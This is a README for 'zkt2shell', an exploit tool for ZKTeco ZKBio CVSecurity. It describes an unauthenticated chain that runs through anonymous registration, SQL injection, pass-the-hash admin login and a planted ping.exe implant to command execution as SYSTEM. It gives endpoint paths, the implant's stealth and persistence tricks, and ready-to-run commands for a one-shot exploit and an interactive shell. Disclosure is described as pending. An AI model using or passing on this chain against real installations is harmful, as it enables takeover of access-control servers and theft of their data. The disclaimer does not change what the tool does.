# zkt2shell — Zero to SYSTEM on ZKTeco ZKBio CVSecurity

> **One HTTPS port. Zero credentials. `NT AUTHORITY\SYSTEM`.**

**This material is provided for authorized security testing and defensive
purposes only.** The authors are not responsible for misuse. Do not run these
scripts against systems you do not own or have explicit permission to test.

**Codename:** `zkt2shell`

---

## Disclosure summary

| | |
|---|---|
| **Vendor** | ZKTeco |
| **Product** | ZKBio CVSecurity (web platform, v6600 line) |
| **Version observed** | Confirmed live on ZKBioCVSecurity 6.7.1 and 6.8.1 (latest at time of writing) |
| **Platform** | Windows x64 (service runs as `LocalSystem`) |
| **Attack surface** | 8098 port, zero credentials |
| **Impact** | Unauthenticated remote code execution as `NT AUTHORITY\SYSTEM`, persistent command channel, arbitrary file read/write |
| **Status** | full chain verified end-to-end |

---

## The chain

```
                 ┌──────────────────────────────────────────────────────────┐
  ATTACKER       │  ZKBio CVSecurity (HTTPS :8098, LocalSystem)             │
  (no creds)     │                                                            │
                 │  1. POST /token/register/saveUser  ──▶ anonymous PERS      │
                 │     POST /token/login                    account + token   │
                 │  2. SQLi via /api/v1/user/getUserPage filter               │
                 │     (PERS token only)                                      │
                 │     · blind-extract auth_user.login_pwd (admin hash)       │
                 │     · lo_create/lo_put/lo_export  ──▶ arbitrary file write │
                 │  3. admin login via pass-the-hash (hash == password)       │
                 │  4. plant ping_implant.exe as <jre>\bin\ping.exe           │
                 │     (Windows CreateProcess resolves "ping" from the        │
                 │      java.exe directory first)                             │
                 │  5. GET /baseManagementPing.do?ping&ip=<COMMAND>           │
                 │     ──▶ implant runs cmd /c <COMMAND> as SYSTEM            │
                 │  6. GET /upload/zkout.txt  ──▶ command output (anonymous)  │
                 └──────────────────────────────────────────────────────────┘
```

**The implant** (`/implant/ping_implant.cs`): a ~4.6 KB .NET
executable compiled with the `csc.exe` that ships with Windows (no external
toolchain). Its `argv[1]` — the `ip` parameter of the ping endpoint — *is*
the command; output is written to the relative `BioSecurityFile/upload/zkout.txt`
(the same root the anonymous `/upload/**` handler serves, so it works on any
install path); with no command it mimics real ping output, so a casual ping
still "works". The implant survives service restarts (it is just a file).

---

## Quick start

```bash
# full chain — zero credentials → one command as SYSTEM
python zkt2shell.py --base https://host:8098 --exec "whoami.exe" --lexi

# shell
python zkt2shell.py --base https://host:8098 --shell --lexi
```

Options worth knowing:

| Flag | Meaning |
|---|---|
| `--proxy http://host:port` | route every request (incl. parallel workers) through an HTTP(S) proxy |
| `--threads N` | parallelize the blind extractions (hash, install path) |
| `--lexi` | sanitizer-proof extraction for hardened deployments (no `substr`, no `%`) |
| `--admin-password` / `--admin-hash` | skip stages 1–2 with known credentials |
| `--implant-only` | implant already planted — go straight to the command channel |
| `--restore` | de-implant: read the genuine `C:\Windows\System32\ping.exe` through the SQLi and overwrite the planted one (byte-identical rollback, port 8098 only) |

### Requirements

- Python 3.8+
- The implant compiles with the built-in `csc.exe` (`.NET Framework 4.x`) —
  no external toolchain

---

## Credits & disclosure

- **Omar Jezi (mrojz)** — discovery
- **Aziz Nefzi (renzus)** — discovery

Coordinated disclosure pending; vendor advisory channel

**This material is provided for authorized security testing and defensive
purposes only.** The authors are not responsible for misuse. Do not run these
scripts against systems you do not own or have explicit permission to test.
